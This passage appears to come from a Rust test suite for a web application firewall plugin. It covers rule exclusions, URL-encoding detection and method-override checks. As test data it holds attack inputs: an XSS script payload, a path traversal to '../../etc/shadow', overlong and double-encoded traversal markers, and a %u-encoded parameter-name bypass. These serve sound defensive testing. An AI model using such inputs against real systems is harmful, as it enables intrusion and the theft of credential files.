    // Without a raw query string the scan reads the parsed map, whose keys are
    // already decoded.
    let plugin = recommended_with_overrides(json!({
        "FE-XSS-001": { "exclude": { "query_params": ["html"] } }
    }));

    let mut request = ctx("GET", "/search");
    request
        .query_params
        .insert("html".into(), "<script>widget()</script>".into());
    let result = plugin.authorize(&mut request).await;
    assert!(
        matches!(result, PluginResult::Continue),
        "{:?}",
        meta(&request, "waf.rule_hits")
    );

    // A stored `%68tml` is not decoded a second time into `html`.
    let mut request = ctx("GET", "/search");
    request
        .query_params
        .insert("%68tml".into(), "<script>".into());
    let result = plugin.authorize(&mut request).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-XSS-001"));
}

#[tokio::test]
async fn materialized_query_whole_url_rules_recheck_without_excluded_pairs() {
    // The whole-URL re-check on the materialized path rebuilds the URL from
    // the parsed map minus the excluded names.
    let plugin = recommended_with_overrides(json!({
        "FE-PATHTRAV-001": { "exclude": { "query_params": ["relpath"] } }
    }));

    let mut request = ctx("GET", "/search");
    request
        .query_params
        .insert("relpath".into(), "../assets/logo.svg".into());
    let result = plugin.authorize(&mut request).await;
    assert!(
        matches!(result, PluginResult::Continue),
        "{:?}",
        meta(&request, "waf.rule_hits")
    );
    assert!(!listed(&request, "waf.rule_hits", "FE-PATHTRAV-001"));

    let mut request = ctx("GET", "/search");
    request
        .query_params
        .insert("relpath".into(), "../assets".into());
    request
        .query_params
        .insert("file".into(), "../../etc/shadow".into());
    let result = plugin.authorize(&mut request).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-PATHTRAV-001"));
}

#[tokio::test]
async fn encoding_specials_judge_the_url_without_excluded_parameters() {
    // `FE-ENCODING-001` is a whole-URL special: with a query exclusion it
    // judges the URL rebuilt without the excluded pairs.
    let strict = recommended_with_overrides(json!({
        "FE-ENCODING-001": { "action": "enforce" }
    }));
    let (result, request) = query(&strict, "code=SAVE50%2525").await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "baseline: the double-encoded marker enforces"
    );
    assert!(listed(&request, "waf.rule_hits", "FE-ENCODING-001"));

    let plugin = recommended_with_overrides(json!({
        "FE-ENCODING-001": { "action": "enforce", "exclude": { "query_params": ["code"] } }
    }));
    let (result, request) = query(&plugin, "code=SAVE50%2525").await;
    assert!(
        matches!(result, PluginResult::Continue),
        "{:?}",
        meta(&request, "waf.rule_hits")
    );
    assert!(!listed(&request, "waf.rule_hits", "FE-ENCODING-001"));

    // The same marker in any other parameter still counts.
    let (result, request) = query(&plugin, "code=ok&next=SAVE50%2525").await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-ENCODING-001"));

    // An encoding stacked deeper than the decode cap follows the same
    // exclusion.
    let deep = "%26amp%3Bamp%3Bamp%3Blt%3Bb";
    let (result, request) = query(&strict, &format!("code={deep}")).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-ENCODING-001"));
    let (result, request) = query(&plugin, &format!("code={deep}")).await;
    assert!(
        matches!(result, PluginResult::Continue),
        "{:?}",
        meta(&request, "waf.rule_hits")
    );
    let (result, _) = query(&plugin, &format!("code=ok&next={deep}")).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[tokio::test]
async fn url_encoding_rules_ignore_valid_multibyte_text_and_score_overlong_once() {
    // Issue #7142: FE-ENCODING-002's URL regex matched every `%E0..` / `%F0..`
    // lead byte, so URL-encoded emoji and Indic/Thai text raised an encoding
    // hit; and an overlong marker on a URL was also reported under
    // FE-ENCODING-001, so disabling 002 did not stop it.
    let plugin = recommended_with_overrides(json!({
        "FE-ENCODING-001": { "action": "enforce" },
        "FE-ENCODING-002": { "action": "enforce" }
    }));
    for valid in [
        "q=%F0%9F%98%80",          // emoji
        "q=%E0%A4%A8%E0%A4%AE",    // Devanagari
        "q=%E0%B8%AA%E0%B8%A7",    // Thai
        "q=%f0%9f%91%8d%e0%ae%a4", // lowercase emoji + Tamil
    ] {
        let (_, request) = query(&plugin, valid).await;
        for rule in ["FE-ENCODING-001", "FE-ENCODING-002"] {
            assert!(
                !listed(&request, "waf.rule_hits", rule),
                "{rule} must not flag valid UTF-8 {valid}: {:?}",
                meta(&request, "waf.rule_hits")
            );
        }
    }

    for overlong in [
        "p=%c0%ae%c0%ae",
        "p=%C0%AF",
        "p=%e0%80%af",
        "p=%F0%80%80%AF",
    ] {
        let (result, request) = query(&plugin, overlong).await;
        assert!(matches!(result, PluginResult::Reject { .. }), "{overlong}");
        assert!(
            listed(&request, "waf.rule_hits", "FE-ENCODING-002"),
            "{overlong}: {:?}",
            meta(&request, "waf.rule_hits")
        );
        assert!(
            !listed(&request, "waf.rule_hits", "FE-ENCODING-001"),
            "overlong UTF-8 belongs to FE-ENCODING-002 only ({overlong})"
        );
    }

    // With FE-ENCODING-002 disabled, an overlong URL marker raises nothing.
    let plugin = recommended_with_overrides(json!({
        "FE-ENCODING-001": { "action": "enforce" },
        "FE-ENCODING-002": { "action": "disabled" }
    }));
    let (_, request) = query(&plugin, "p=%c0%ae%c0%ae").await;
    for rule in ["FE-ENCODING-001", "FE-ENCODING-002"] {
        assert!(!listed(&request, "waf.rule_hits", rule), "{rule}");
    }
}

#[tokio::test]
async fn a_method_override_exclusion_covers_the_override_special() {
    // `FE-HEADER-002` fires, through its special, on an override that differs
    // from the request method. A header exclusion suppresses it,
    // case-insensitively.
    let strict = recommended_with_overrides(json!({}));
    let (result, request) = with_header(&strict, "x-http-method-override", "DELETE").await;
    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "baseline: the method override enforces"
    );
    assert!(listed(&request, "waf.rule_hits", "FE-HEADER-002"));

    let plugin = recommended_with_overrides(json!({
        "FE-HEADER-002": { "exclude": { "headers": ["X-HTTP-Method-Override"] } }
    }));
    let (result, request) = with_header(&plugin, "x-http-method-override", "DELETE").await;
    assert!(
        matches!(result, PluginResult::Continue),
        "{:?}",
        meta(&request, "waf.rule_hits")
    );
    assert!(!listed(&request, "waf.rule_hits", "FE-HEADER-002"));

    // Excluding an unrelated header leaves the override inspected.
    let unrelated = recommended_with_overrides(json!({
        "FE-HEADER-002": { "exclude": { "headers": ["x-other"] } }
    }));
    let (result, request) = with_header(&unrelated, "x-http-method-override", "DELETE").await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-HEADER-002"));
}

#[tokio::test]
async fn a_method_override_that_restates_the_request_method_is_not_a_hit() {
    // The rule is special-only: the header's presence alone is not the
    // signal, an override to a different method is.
    let strict = recommended_with_overrides(json!({}));
    for same in ["GET", "get"] {
        let (result, request) = with_header(&strict, "x-http-method-override", same).await;
        assert!(
            matches!(result, PluginResult::Continue),
            "{:?}",
            meta(&request, "waf.rule_hits")
        );
        assert!(!listed(&request, "waf.rule_hits", "FE-HEADER-002"));
    }
    let (_, request) = with_header(&strict, "x-http-method-override", "DELETE").await;
    assert!(listed(&request, "waf.rule_hits", "FE-HEADER-002"));
}

#[tokio::test]
async fn a_percent_u_name_is_not_an_excluded_name() {
    // Only IIS-style parsers decode `%u`; elsewhere `%u0068tml` is its own
    // parameter, so a payload under it must not ride the `html` exclusion.
    let plugin = recommended_with_overrides(json!({
        "FE-XSS-001": { "exclude": { "query_params": ["html"] } }
    }));
    let (result, request) = query(&plugin, "%u0068tml=%3Cscript%3Ewidget()%3C/script%3E").await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(listed(&request, "waf.rule_hits", "FE-XSS-001"));
}

#[test]
fn exclusions_are_validated_against_the_rule_target() {
    let wrong_kind = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-XSS-001": { "exclude": { "cookies": ["prefs"] } } }
    }))
    .unwrap_err();
    assert!(
        wrong_kind.contains("has no cookies to exclude"),
        "{wrong_kind}"
    );

    let body_rule = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-XSS-001-B": { "exclude": { "query_params": ["q"] } } }
    }))
    .unwrap_err();
    assert!(
        body_rule.contains("has no query_params to exclude"),
        "{body_rule}"
    );

    let empty = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-XSS-001": { "exclude": {} } }
    }))
    .unwrap_err();
    assert!(empty.contains("must name at least one"), "{empty}");

    let typo = waf(json!({
        "mode": "monitor",
        "rule_overrides": { "FE-XSS-001": { "exclude": { "query_param": ["q"] } } }
    }))
    .unwrap_err();
    assert!(typo.contains("query_param"), "{typo}");
}
